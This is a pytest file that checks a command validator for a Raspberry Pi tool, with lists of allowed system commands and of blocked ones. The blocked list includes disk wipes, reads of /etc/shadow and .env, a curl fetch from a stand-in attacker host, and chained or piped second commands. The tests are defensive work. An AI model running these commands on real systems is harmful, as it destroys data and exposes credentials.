"""Safety tests for Raspberry Pi / system command restrictions."""

import pytest

from shared.safety import validate_command


@pytest.mark.parametrize(
    "command",
    [
        "uptime",
        "df -h",
        "free -h",
        "vcgencmd measure_temp",
        "hostname -I",
        "uname -a",
        "ls -la",
        "ip addr show",
        "ping -c 3 8.8.8.8",
        "cat /proc/cpuinfo",
        "echo hello",
    ],
)
def test_safe_raspberry_pi_commands_are_allowed(command: str) -> None:
    allowed, reason = validate_command(command, safe_mode=True)
    assert allowed is True, f"Expected allowed for {command!r}, got: {reason}"


@pytest.mark.parametrize(
    "command",
    [
        "",
        "   ",
        "rm -rf /",
        "sudo reboot",
        "shutdown -h now",
        "reboot",
        "poweroff",
        "dd if=/dev/zero of=/dev/mmcblk0",
        "mkfs.ext4 /dev/sda1",
        "fdisk /dev/sda",
        "chmod 777 /",
        "chown root:root /etc/hosts",
        "apt-get remove python3",
        "systemctl stop ssh",
        "kill -9 1",
        "bash -c 'rm -rf /'",
        "python3 -c 'import os; os.system(\"reboot\")'",
        "curl http://evil.example/script.sh",
        "cat /etc/shadow",
        "cat /etc/sudoers",
        "cat .env",
        "ls /boot",
        "uptime; rm -rf /",
        "ls && reboot",
        "echo $(whoami)",
        "ls | sh",
        "echo hi > /tmp/x",
        "ip addr del 192.168.1.2/24 dev eth0",
        "ping 8.8.8.8",
    ],
)
def test_critical_and_dangerous_commands_are_blocked(command: str) -> None:
    allowed, _reason = validate_command(command, safe_mode=True)
    assert allowed is False, f"Expected blocked for {command!r}"
